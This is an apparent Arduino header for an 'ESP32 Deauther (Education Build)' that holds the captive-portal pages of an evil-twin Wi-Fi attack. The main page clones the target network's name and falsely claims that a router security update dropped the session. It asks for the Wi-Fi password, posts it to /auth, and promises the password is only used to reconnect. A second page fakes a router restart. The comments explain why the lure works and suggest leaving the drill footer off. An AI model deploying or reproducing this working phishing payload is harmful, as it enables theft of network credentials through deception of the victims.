/*
   ESP32 Deauther (Education Build) - captive portal pages

   Deliberately generic: no real vendor's name, logo or branding appears
   anywhere. A page that impersonated a specific manufacturer would be a
   forgery of that company's property, and it would also make the lab
   pointless outside the one classroom that owns that router. What sells
   the attack to a victim is not the logo - it is that the page appeared by
   itself, on the network they trust, right after they got disconnected.

   %SSID% is substituted with the cloned network name before sending.

   If you want the portal to be visibly a drill, uncomment PORTAL_LAB_FOOTER
   in config.h. Leave it off if you want students to experience how little
   there is to notice.
 */

#pragma once

#include <Arduino.h>

static const char PORTAL_HTML[] PROGMEM = R"rawliteral(
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Wi-Fi Authentication Required</title>
<style>
  :root { color-scheme: light; }
  * { box-sizing: border-box; }
  body {
    margin: 0; min-height: 100vh;
    display: flex; align-items: center; justify-content: center;
    background: #eef1f5;
    font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif;
    color: #1c2430; padding: 20px;
  }
  .card {
    background: #fff; width: 100%; max-width: 380px;
    border-radius: 12px; padding: 28px 24px;
    box-shadow: 0 2px 18px rgba(20,30,50,.12);
  }
  .icon {
    width: 46px; height: 46px; margin: 0 auto 16px;
    border-radius: 50%; background: #e8f0fe;
    display: flex; align-items: center; justify-content: center;
    font-size: 22px;
  }
  h1 { font-size: 19px; margin: 0 0 6px; text-align: center; font-weight: 600; }
  .net { text-align: center; font-size: 14px; color: #5a6675; margin: 0 0 20px; }
  .net b { color: #1c2430; }
  p.msg { font-size: 13.5px; line-height: 1.5; color: #495563; margin: 0 0 20px; }
  label { display: block; font-size: 13px; font-weight: 600; margin-bottom: 6px; }
  input[type=password] {
    width: 100%; padding: 11px 12px; font-size: 15px;
    border: 1px solid #ccd4de; border-radius: 7px; outline: none;
  }
  input[type=password]:focus { border-color: #1a73e8; box-shadow: 0 0 0 3px rgba(26,115,232,.15); }
  button {
    width: 100%; margin-top: 18px; padding: 12px;
    font-size: 15px; font-weight: 600; color: #fff;
    background: #1a73e8; border: 0; border-radius: 7px; cursor: pointer;
  }
  button:active { background: #1666cf; }
  .err {
    background: #fdecea; color: #a3261c; font-size: 13px;
    padding: 10px 12px; border-radius: 7px; margin: 0 0 16px;
  }
  .foot { margin-top: 18px; font-size: 11.5px; color: #8a94a3; text-align: center; line-height: 1.5; }
</style>
</head>
<body>
  <form class="card" method="POST" action="/auth">
    <div class="icon">&#128274;</div>
    <h1>Authentication Required</h1>
    <p class="net">Network: <b>%SSID%</b></p>
    %ERROR%
    <p class="msg">
      This network dropped your session because the router applied a
      security update. Confirm the Wi-Fi password to reconnect.
    </p>
    <label for="pw">Wi-Fi password</label>
    <input id="pw" type="password" name="password" required minlength="8" maxlength="63" autocomplete="off" autofocus>
    <button type="submit">Reconnect</button>
    <div class="foot">Your password is only used to re-establish this connection.</div>
  </form>
</body>
</html>
)rawliteral";

static const char PORTAL_DONE_HTML[] PROGMEM = R"rawliteral(
<!doctype html>
<html lang="en">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Reconnecting</title>
<style>
  body {
    margin: 0; min-height: 100vh; display: flex; align-items: center; justify-content: center;
    background: #eef1f5; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Arial, sans-serif;
    color: #1c2430; padding: 20px;
  }
  .card {
    background: #fff; width: 100%; max-width: 380px; border-radius: 12px;
    padding: 32px 24px; text-align: center; box-shadow: 0 2px 18px rgba(20,30,50,.12);
  }
  h1 { font-size: 19px; margin: 0 0 10px; font-weight: 600; }
  p { font-size: 13.5px; color: #495563; line-height: 1.6; margin: 0; }
  .spin {
    width: 34px; height: 34px; margin: 0 auto 18px;
    border: 3px solid #dbe2ea; border-top-color: #1a73e8;
    border-radius: 50%; animation: r 0.9s linear infinite;
  }
  @keyframes r { to { transform: rotate(360deg); } }
</style>
</head>
<body>
  <div class="card">
    <div class="spin"></div>
    <h1>Applying settings</h1>
    <p>The router is restarting its wireless radio.<br>
       Your device will reconnect automatically in about a minute.</p>
  </div>
</body>
</html>
)rawliteral";
